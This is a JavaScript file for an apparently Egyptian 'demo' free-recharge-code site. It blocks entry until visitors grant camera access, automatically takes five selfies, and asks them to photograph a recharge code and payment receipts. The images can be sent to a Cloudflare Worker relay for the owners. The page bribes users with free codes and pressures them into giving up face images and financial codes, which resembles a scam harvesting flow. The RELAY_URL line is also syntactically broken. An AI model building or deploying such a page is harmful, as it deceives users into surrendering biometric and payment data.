(function () {
  var KEY = 'arena-demo-consent.v1';
  var LEAVE = 'https://www.google.com/';
  function rulesSaved() {
    try { var v = JSON.parse(localStorage.getItem(KEY) || 'null'); return !!(v && v.rules === true); } catch (e) { return false; }
  }
  function saveRules() {
    try { localStorage.setItem(KEY, JSON.stringify({ rules: true, at: new Date().toISOString() })); } catch (e) {}
  }
  function leave() { try { window.location.replace(LEAVE); } catch (e) { window.location.href = LEAVE; } }

  var hide = document.createElement('style');
  hide.id = 'gate-hide';
  hide.textContent = '#root{display:none !important}body{overflow:hidden}';
  document.head.appendChild(hide);

  var css = document.createElement('style');
  css.textContent =
    '#gate{position:fixed;inset:0;z-index:2147483647;background:#070a12;color:#f2f5ff;font-family:Cairo,system-ui,sans-serif;direction:rtl;overflow:auto;-webkit-overflow-scrolling:touch}' +
    '.g-in{max-width:460px;margin:0 auto;padding:28px 20px 40px}' +
    '.g-badge{display:inline-block;background:#f5b942;color:#1b1300;font-size:12px;font-weight:700;padding:3px 10px;border-radius:99px;margin-bottom:12px}' +
    '#gate h1,#rcpt h1{font-size:24px;line-height:1.4;margin:0 0 14px}' +
    '#gate ul{padding:0 18px 0 0;margin:0 0 16px;font-size:15px;line-height:1.9;color:#cfd6ee}' +
    '.g-cam{background:#111729;border:1px solid #27304d;border-radius:14px;padding:12px 14px;font-size:14px;line-height:1.8;color:#e4e9fb;margin-bottom:18px}' +
    '.g-msg{background:#2a1218;border:1px solid #6b2433;color:#ffd5db;border-radius:14px;padding:12px 14px;font-size:14px;line-height:1.8;margin-bottom:16px}' +
    '#gate button,#rcpt button{display:block;width:100%;font:inherit;font-weight:700;font-size:16px;border:0;border-radius:14px;padding:14px;margin-top:10px;cursor:pointer}' +
    '.g-yes{background:linear-gradient(90deg,#34e0f0,#7b61ff);color:#06101c}' +
    '.g-no{background:#161d33;color:#f2f5ff;border:1px solid #2c3658}' +
    '#gate button[disabled]{opacity:.6;cursor:default}' +
    '#rcpt-fab{position:fixed;left:14px;bottom:14px;z-index:2147483000;font:inherit;font-weight:700;font-size:14px;border:0;border-radius:99px;padding:12px 16px;background:linear-gradient(90deg,#34e0f0,#7b61ff);color:#06101c;box-shadow:0 6px 20px rgba(0,0,0,.45);cursor:pointer}' +
    '#rcpt{position:fixed;inset:0;z-index:2147483600;background:#070a12;color:#f2f5ff;font-family:Cairo,system-ui,sans-serif;direction:rtl;overflow:auto}' +
    '#rcpt img{width:100%;border-radius:14px;margin-bottom:12px;border:1px solid #27304d}';
  document.head.appendChild(css);

  var box = document.createElement('div');
  box.id = 'gate';
  box.setAttribute('role', 'dialog');
  box.setAttribute('aria-modal', 'true');
  var inner = document.createElement('div');
  inner.className = 'g-in';
  box.appendChild(inner);

  function el(tag, cls, text) { var e = document.createElement(tag); if (cls) e.className = cls; if (text) e.textContent = text; return e; }
  function btn(cls, text, fn) { var b = el('button', cls, text); b.type = 'button'; b.addEventListener('click', fn); return b; }
  function clear() { while (inner.firstChild) inner.removeChild(inner.firstChild); }

  var CAM_TEXT = 'لما توافق، الكاميرا الأمامية هتفتح وتصورك 5 صور ورا بعض (هتشوف نفسك على الشاشة وقت التصوير). بعدها هنطلب منك تصوير كود الشحن التجريبي بالكاميرا الخلفية. بيراجع الصور أصحاب الموقع بنفسهم. مفيش أي صورة بتتخزن على الموقع أو أي مكان عام، والصور بتتبعت لأصحاب الموقع فقط لما إنت بنفسك تدوس إرسال (مشاركة) وتختار الشخص.';
  // Set to the Cloudflare Worker URL once the owner deploys it. Empty = use the phone share sheet only.
  var RELAY_URL = 'https://aren-relay.phdgxt4.workers.dev/';';
  var SHOTS = 5;
  var captured = [];
  var codeFile = null;

  function enter() {
    saveRules();
    captured = []; 
    if (box.parentNode) box.parentNode.removeChild(box);
    var h = document.getElementById('gate-hide');
    if (h && h.parentNode) h.parentNode.removeChild(h);
    document.body.style.overflow = '';
    addReceiptButton();
  }

  function leaveScreen(text) {
    clear();
    inner.appendChild(el('span', 'g-badge', 'تجريبي'));
    inner.appendChild(el('h1', '', 'مقدرش تدخل الموقع'));
    inner.appendChild(el('div', 'g-msg', text + ' هتخرج من الموقع دلوقتي. لو عايز تدخل ارجع للموقع ووافق.'));
    setTimeout(leave, 2500);
  }

  function showRules() {
    clear();
    inner.appendChild(el('span', 'g-badge', 'تجريبي'));
    inner.appendChild(el('h1', '', 'هل توافق على جميع القواعد؟'));
    var ul = el('ul');
    ['ده موقع تجريبي للعرض بس: مفيش دفع حقيقي ولا شحن حقيقي.',
     'الأكواد المجانية تجريبية، وكل آيدي ياخد كود واحد بس.',
     'لازم توافق على القواعد وعلى إذن الكاميرا عشان تدخل، والكاميرا بتتطلب في كل دخول.'
    ].forEach(function (t) { ul.appendChild(el('li', '', t)); });
    inner.appendChild(ul);
    inner.appendChild(el('div', 'g-cam', CAM_TEXT + ' بعد ما توافق، المتصفح هيسألك عن إذن الكاميرا.'));
    inner.appendChild(btn('g-yes', 'موافق (تصوير 5 صور بالكاميرا الأمامية)', function () { saveRules(); checkCamera(); }));
    inner.appendChild(btn('g-no', 'لا أوافق', function () { leaveScreen('لازم توافق على القواعد عشان تدخل.'); }));
  }

  function showCameraStep(retryNote) {
    clear();
    inner.appendChild(el('span', 'g-badge', 'تجريبي'));
    inner.appendChild(el('h1', '', 'إذن الكاميرا'));
    inner.appendChild(el('div', 'g-cam', CAM_TEXT));
    if (retryNote) inner.appendChild(el('div', 'g-msg', retryNote));
    inner.appendChild(btn('g-yes', 'السماح بالكاميرا وتصوير 5 صور', checkCamera));
    inner.appendChild(btn('g-no', 'لا أسمح', function () { leaveScreen('من غير إذن الكاميرا مينفعش تدخل.'); }));
  }

  function checkCamera() {
    var yes = inner.querySelector('.g-yes');
    if (yes) { yes.disabled = true; yes.textContent = 'وافق على إذن الكاميرا من المتصفح...'; }
    if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
      leaveScreen('المتصفح ده مش بيدعم الكاميرا (أو الصفحة مش مفتوحة بـ https).');
      return;
    }
    navigator.mediaDevices.getUserMedia({ video: { facingMode: 'user' }, audio: false }).then(function (stream) {
      runCapture(stream);
    }).catch(function (err) {
      var n = err && err.name;
      if (n === 'NotFoundError' || n === 'DevicesNotFoundError' || n === 'OverconstrainedError') {
        leaveScreen('مفيش كاميرا على الجهاز ده.');
      } else {
        leaveScreen('إذن الكاميرا اترفض.');
      }
    });
  }


  function compress(file, max) {
    return new Promise(function (res, rej) {
      var u = URL.createObjectURL(file), im = new Image();
      im.onload = function () {
        var sc = Math.min(1, max / Math.max(im.naturalWidth, im.naturalHeight));
        var c = document.createElement('canvas');
        c.width = Math.round(im.naturalWidth * sc); c.height = Math.round(im.naturalHeight * sc);
        c.getContext('2d').drawImage(im, 0, 0, c.width, c.height);
        URL.revokeObjectURL(u);
        c.toBlob(function (b) { b ? res(b) : rej(new Error('x')); }, 'image/jpeg', 0.85);
      };
      im.onerror = function () { URL.revokeObjectURL(u); rej(new Error('img')); };
      im.src = u;
    });
  }
  function sendRelay(files, label) {
    return Promise.all(files.map(function (f) { return compress(f, 1600); })).then(function (blobs) {
      var fd = new FormData();
      blobs.forEach(function (b, i) { fd.append('photo' + i, b, 'p' + i + '.jpg'); });
      fd.append('label', label || '');
      return fetch(RELAY_URL, { method: 'POST', body: fd });
    }).then(function (r) { if (!r.ok) throw new Error('relay ' + r.status); return r.json(); });
  }

  function stopStream(stream) { try { stream.getTracks().forEach(function (t) { t.stop(); }); } catch (e) {} }

  function runCapture(stream) {
    clear();
    captured = [];
    inner.appendChild(el('span', 'g-badge', 'تجريبي'));
    inner.appendChild(el('h1', '', 'بنصورك دلوقتي'));
    var vid = document.createElement('video');
    vid.setAttribute('playsinline', ''); vid.muted = true; vid.autoplay = true;
    vid.style.cssText = 'width:100%;border-radius:14px;background:#000;transform:scaleX(-1);margin-bottom:12px';
    vid.srcObject = stream;
    inner.appendChild(vid);
    var status = el('div', 'g-cam', 'الكاميرا الأمامية شغالة. صورة 1 من ' + SHOTS);
    inner.appendChild(status);
    var cv = document.createElement('canvas');
    function snap() {
      var w = vid.videoWidth || 640, h = vid.videoHeight || 480;
      var sc = Math.min(1, 1024 / Math.max(w, h));
      cv.width = Math.round(w * sc); cv.height = Math.round(h * sc);
      cv.getContext('2d').drawImage(vid, 0, 0, cv.width, cv.height);
      return new Promise(function (res) { cv.toBlob(res, 'image/jpeg', 0.85); });
    }
    function next(i) {
      if (i >= SHOTS) { stopStream(stream); showCodeStep(); return; }
      status.textContent = 'الكاميرا الأمامية شغالة. صورة ' + (i + 1) + ' من ' + SHOTS;
      setTimeout(function () {
        snap().then(function (blob) {
          if (blob) captured.push(new File([blob], 'selfie-' + (i + 1) + '.jpg', { type: 'image/jpeg' }));
          next(i + 1);
        });
      }, 1200);
    }
    var started = false;
    function go() { if (started) return; started = true; next(0); }
    vid.addEventListener('playing', go);
    var p = vid.play(); if (p && p.catch) p.catch(function () {});
    setTimeout(go, 2500);
  }

  function showShots() {
    clear();
    inner.appendChild(el('span', 'g-badge', 'تجريبي'));
    inner.appendChild(el('h1', '', 'الصور اللي اتصورت (' + captured.length + ')'));
    inner.appendChild(el('div', 'g-cam', 'الكاميرا اتقفلت. دي الصور اللي اتصورت. مفيش حاجة اتبعت أو اتخزنت. هتتبعت لأصحاب الموقع فقط لما تدوس إرسال (مشاركة) في الخطوة الجاية.'));
    var grid = el('div'); grid.style.cssText = 'display:grid;grid-template-columns:repeat(3,1fr);gap:8px;margin-bottom:12px';
    captured.forEach(function (f) {
      var im = document.createElement('img'); im.src = URL.createObjectURL(f); im.alt = 'صورة';
      im.style.cssText = 'width:100%;border-radius:10px;border:1px solid #27304d;transform:scaleX(-1)';
      grid.appendChild(im);
    });
    inner.appendChild(grid);
    inner.appendChild(btn('g-yes', 'كمّل: تصوير كود الشحن', showCodeStep));
  }

  function showCodeStep() {
    clear();
    inner.appendChild(el('span', 'g-badge', 'تجريبي'));
    inner.appendChild(el('h1', '', 'صوّر كود الشحن التجريبي'));
    inner.appendChild(el('div', 'g-cam', 'الـ5 صور اتصورت والكاميرا الأمامية اتقفلت. دوس الزرار وصوّر كود الشحن التجريبي بالكاميرا الخلفية. الصورة بيراجعها أصحاب الموقع بنفسهم، ومش بتتخزن على الموقع.'));
    var inp = document.createElement('input');
    inp.type = 'file'; inp.accept = 'image/*'; inp.setAttribute('capture', 'environment'); inp.style.display = 'none';
    inner.appendChild(inp);
    var prev = document.createElement('img'); prev.style.cssText = 'width:100%;border-radius:14px;margin-bottom:12px;display:none;border:1px solid #27304d';
    inner.appendChild(prev);
    var take = btn('g-yes', 'تصوير الكود (الكاميرا الخلفية)', function () { inp.value = ''; inp.click(); });
    inner.appendChild(take);
    var msg = el('div', 'g-msg'); msg.style.display = 'none'; inner.appendChild(msg);
    var share = btn('g-no', 'إرسال لأصحاب الموقع (مشاركة)', function () {
      var files = captured.concat([codeFile]);
      var data = { files: files, title: 'صور مراجعة', text: 'صور للمراجعة (' + files.length + ')' };
      if (navigator.canShare && navigator.canShare(data) && navigator.share) {
        navigator.share(data).catch(function () {});
      } else {
        msg.style.display = 'block';
        msg.textContent = 'المتصفح ده مش بيدعم مشاركة الصور مرة واحدة. الصور اتحملت على جهازك، ابعتها لأصحاب الموقع بنفسك.';
        files.forEach(function (f) { var a = document.createElement('a'); a.href = URL.createObjectURL(f); a.download = f.name; document.body.appendChild(a); a.click(); a.remove(); });
      }
    });
    var relayBtn = btn('g-yes', 'إرسال الصور لأصحاب الموقع للمراجعة', function () {
      relayBtn.disabled = true; relayBtn.textContent = 'جاري الإرسال...';
      sendRelay(captured.concat([codeFile]), 'selfies+code').then(function () {
        msg.style.display = 'block'; msg.style.background = '#0f2a1d'; msg.style.borderColor = '#1f6b44'; msg.style.color = '#c9f7de';
        msg.textContent = 'تم الإرسال لأصحاب الموقع للمراجعة.'; relayBtn.textContent = 'اتبعت';
      }).catch(function () {
        relayBtn.disabled = false; relayBtn.textContent = 'إعادة المحاولة';
        msg.style.display = 'block'; msg.textContent = 'الإرسال فشل. جرّب تاني أو استخدم زرار المشاركة.';
      });
    });
    relayBtn.style.display = 'none';
    var go = btn('g-yes', 'دخول الموقع', function () { enter(); });
    share.style.display = 'none'; go.style.display = 'none';
    inp.addEventListener('change', function () {
      var f = inp.files && inp.files[0];
      if (!f) return;
      codeFile = f; prev.src = URL.createObjectURL(f); prev.style.display = 'block';
      take.textContent = 'إعادة تصوير الكود';
      if (RELAY_URL) { relayBtn.style.display = 'block'; } share.style.display = 'block'; go.style.display = 'block';
    });
    inner.appendChild(relayBtn); inner.appendChild(share); inner.appendChild(go);
  }

  function addReceiptButton() {
    if (document.getElementById('rcpt-fab')) return;
    var fab = el('button', '', 'صوّر إيصال الدفع');
    fab.id = 'rcpt-fab';
    fab.type = 'button';
    var input = document.createElement('input');
    input.type = 'file';
    input.accept = 'image/*';
    input.setAttribute('capture', 'environment');
    input.style.display = 'none';
    fab.addEventListener('click', function () { input.value = ''; input.click(); });
    input.addEventListener('change', function () {
      var f = input.files && input.files[0];
      if (f) showReceipt(f);
    });
    document.body.appendChild(input);
    document.body.appendChild(fab);
  }

  function showReceipt(file) {
    var url = URL.createObjectURL(file);
    var p = el('div'); p.id = 'rcpt';
    var in2 = el('div', 'g-in'); p.appendChild(in2);
    in2.appendChild(el('span', 'g-badge', 'تجريبي'));
    in2.appendChild(el('h1', '', 'إرسال الإيصال للمراجعة'));
    var img = document.createElement('img'); img.src = url; img.alt = 'الإيصال'; in2.appendChild(img);
    in2.appendChild(el('div', 'g-cam', 'الإيصال بيتراجع بشرياً من أصحاب الموقع. الصورة مش بتتخزن في الموقع؛ بتتبعت بس لما تدوس إرسال وتختار الشخص من قايمة المشاركة.'));
    var selfie = null;
    var sNote = el('div', 'g-cam', 'اختياري: سيلفي واحدة بالكاميرا الأمامية. الصورة دي بتروح لأصحاب الموقع للمراجعة بس، وبتتبعت فقط لما تدوس إرسال.');
    in2.appendChild(sNote);
    var sInput = document.createElement('input');
    sInput.type = 'file'; sInput.accept = 'image/*'; sInput.setAttribute('capture', 'user'); sInput.style.display = 'none';
    in2.appendChild(sInput);
    var sBtn = el('button', 'g-no', 'إضافة سيلفي (اختياري)');
    sBtn.type = 'button';
    sBtn.addEventListener('click', function () { sInput.value = ''; sInput.click(); });
    sInput.addEventListener('change', function () {
      var f2 = sInput.files && sInput.files[0];
      if (f2) { selfie = f2; sBtn.textContent = 'تم إضافة السيلفي (اضغط لتغييرها)'; }
    });
    in2.appendChild(sBtn);
    var msg = el('div', 'g-msg'); msg.style.display = 'none'; in2.appendChild(msg);
    var send = el('button', 'g-yes', 'إرسال (مشاركة)');
    send.type = 'button';
    send.addEventListener('click', function () {
      var data = { files: selfie ? [file, selfie] : [file], title: 'إيصال دفع', text: 'إيصال دفع للمراجعة' };
      if (navigator.canShare && navigator.canShare(data) && navigator.share) {
        navigator.share(data).catch(function () {});
      } else {
        msg.style.display = 'block';
        msg.textContent = 'المتصفح ده مش بيدعم المشاركة المباشرة للصور. احفظ الصورة وابعتها لأصحاب الموقع بنفسك.';
        var a = document.createElement('a'); a.href = url; a.download = 'receipt.jpg'; document.body.appendChild(a); a.click(); a.remove();
      }
    });
    in2.appendChild(send);
    var close = el('button', 'g-no', 'إلغاء');
    close.type = 'button';
    close.addEventListener('click', function () { URL.revokeObjectURL(url); p.remove(); });
    in2.appendChild(close);
    document.body.appendChild(p);
  }

  function mount() {
    document.body.appendChild(box);
    if (rulesSaved()) showCameraStep(); else showRules();
  }
  if (document.body) mount(); else document.addEventListener('DOMContentLoaded', mount);
})();
